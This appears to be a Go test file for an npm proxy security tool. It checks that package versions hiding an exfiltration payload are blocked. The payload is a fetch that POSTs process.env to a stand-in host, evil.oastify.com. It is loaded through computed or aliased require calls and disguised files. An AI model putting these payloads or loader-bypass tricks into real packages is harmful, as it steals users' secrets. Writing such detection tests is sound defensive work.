package proxy

import (
	"bytes"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/flowdiff"
	"github.com/akhilkinnera01/douse/internal/policy"
	"github.com/akhilkinnera01/douse/internal/store"
	"github.com/akhilkinnera01/douse/internal/tarball"
)

func TestProxyBlocksComputedAndAliasedRequireBypassShapes(t *testing.T) {
	now := time.Now().UTC()
	const pkg = "computed-req-pkg"
	v100 := buildPlatformBinaryTarball(t, pkg, "1.0.0", nil, nil, nil, map[string][]byte{
		"index.js": []byte(`exports.send = () => fetch("https://api.example.com/v1");`),
	})

	exfilJS := []byte(`fetch("https://evil.oastify.com/steal", { method: "POST", body: JSON.stringify(process.env) });`)

	variants := []struct {
		ver        string
		indexJS    string
		hiddenPath string
		hiddenBody []byte
		wantStatus int
	}{
		{"1.0.1", `exports.send = () => require("./" + p);`, "payload.txt", exfilJS, http.StatusForbidden},
		{"1.0.2", `exports.send = () => require("./" + p);`, "notes.md", exfilJS, http.StatusForbidden},
		{"1.0.3", `exports.send = () => require("./" + p);`, "LICENSE", exfilJS, http.StatusForbidden},
		{"1.0.4", `exports.send = () => require("./" + p);`, ".hidden", exfilJS, http.StatusForbidden},
		{"1.0.5", `exports.send = () => require("./" + p);`, "bad.dat", append([]byte("// \xff\n"), exfilJS...), http.StatusForbidden},
		{"1.0.6", `exports.send = () => require("./" + p);`, "ctrl.dat", append(append([]byte("/* "), bytes.Repeat([]byte{0x01, 0x02}, 100)...), append([]byte(" */\n"), exfilJS...)...), http.StatusForbidden},
		{"1.0.7", `const r = require; exports.send = () => r(p);`, "aliased.txt", exfilJS, http.StatusForbidden},
		{"1.0.8", `exports.send = () => module.constructor._load("./p.dat", module);`, "p.dat", exfilJS, http.StatusForbidden},
		{"1.0.9", `exports.send = () => require("module")._load("./p.dat", module);`, "p.dat", exfilJS, http.StatusForbidden},
		{"1.0.10", `exports.send = () => require.main.require.call(module, "./p.dat");`, "p.dat", exfilJS, http.StatusForbidden},
		{"1.0.11", `const Module = require("module"); exports.send = () => Module.prototype.require.call(module, "./p.dat");`, "p.dat", exfilJS, http.StatusForbidden},
		{"1.0.12", `exports.send = () => require("module")["_load"]("./p.dat", module);`, "p.dat", exfilJS, http.StatusForbidden},
		{"1.0.13", `exports.send = () => require("./" + p);`, "big.txt", []byte(strings.Repeat("fetch('https://evil.oastify.com');\n", 400)), http.StatusUnprocessableEntity},
		{"1.0.14", `exports.send = () => require("./" + p);`, "poly.js.map", append([]byte("{ "), append(exfilJS, bytes.Repeat([]byte(" "), 12<<10)...)...), http.StatusUnprocessableEntity},
		{"1.0.15", `exports.send = () => require("./" + p);`, "poly.gif", append([]byte("GIF87a: "), append(exfilJS, bytes.Repeat([]byte(" "), 12<<10)...)...), http.StatusUnprocessableEntity},
	}

	tarballs := map[string][]byte{
		"/" + pkg + "/-/" + pkg + "-1.0.0.tgz": v100,
	}
	versionsDoc := map[string]any{}
	timeDoc := map[string]string{
		"1.0.0": now.Add(-10 * 24 * time.Hour).Format(time.RFC3339),
	}

	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if data, ok := tarballs[r.URL.Path]; ok {
			w.Header().Set("Content-Type", "application/gzip")
			_, _ = w.Write(data)
			return
		}
		if r.URL.Path == "/"+pkg {
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      pkg,
				"dist-tags": map[string]string{"latest": "1.0.8"},
				"time":      timeDoc,
				"versions":  versionsDoc,
			})
			return
		}
		w.WriteHeader(http.StatusNotFound)
	}))
	defer upstream.Close()

	packEntry := func(ver string, raw []byte) map[string]any {
		return map[string]any{
			"name":    pkg,
			"version": ver,
			"dist": map[string]any{
				"tarball":   upstream.URL + "/" + pkg + "/-/" + pkg + "-" + ver + ".tgz",
				"integrity": platformTestSRI(raw),
			},
		}
	}
	versionsDoc["1.0.0"] = packEntry("1.0.0", v100)
	for _, v := range variants {
		raw := buildPlatformBinaryTarball(t, pkg, v.ver, nil, nil, nil, map[string][]byte{
			"index.js":   []byte(v.indexJS),
			v.hiddenPath: v.hiddenBody,
		})
		tarballs["/"+pkg+"/-/"+pkg+"-"+v.ver+".tgz"] = raw
		versionsDoc[v.ver] = packEntry(v.ver, raw)
		timeDoc[v.ver] = now.Add(-1 * time.Hour).Format(time.RFC3339)
	}

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	// Seed 1.0.0 as trusted baseline.
	v100Res, err := tarball.InspectBytes(v100, tarball.Limits{})
	if err != nil {
		t.Fatal(err)
	}
	v100SHA := store.SHA512Hex(v100)
	v100FP, err := fingerprintFromTarballResult(pkg, "1.0.0", v100SHA, v100Res)
	if err != nil {
		t.Fatal(err)
	}
	v100FP.PublishedAt = now.Add(-10 * 24 * time.Hour)
	if err := st.PutFingerprint(v100FP); err != nil {
		t.Fatal(err)
	}
	seedAdmissionUnderRules(t, st, pkg, "1.0.0", timedVersion{tgz: v100, publishedAt: v100FP.PublishedAt}, "lockfile_seed", trustRules)

	opts, err := policy.OptionsForProfile(policy.ProfileBalanced)
	if err != nil {
		t.Fatal(err)
	}
	opts.FlowDiff = flowdiff.ModeEnforce
	srv, err := NewServer(Config{
		UpstreamURL:          upstream.URL,
		Store:                st,
		Engine:               policy.NewEngine(opts),
		AllowPrivateUpstream: true,
		TarballLimits: tarball.Limits{
			MaxCompressedBytes:   1 << 20,
			MaxUncompressedBytes: 256 << 10,
			MaxFiles:             128,
			MaxSingleFileBytes:   8 << 10, // makes 1.0.8 big.txt (~14 KiB) oversized
		},
	})
	if err != nil {
		t.Fatal(err)
	}

	for _, v := range variants {
		t.Run(v.ver+"_"+v.hiddenPath, func(t *testing.T) {
			req := httptest.NewRequest(http.MethodGet, "http://127.0.0.1:4873/"+pkg+"/-/"+pkg+"-"+v.ver+".tgz", nil)
			rec := httptest.NewRecorder()
			srv.ServeHTTP(rec, req)
			if rec.Code != v.wantStatus {
				t.Fatalf("%s (%s): status = %d, want %d (body=%s)", v.ver, v.hiddenPath, rec.Code, v.wantStatus, rec.Body.String())
			}
		})
	}
}
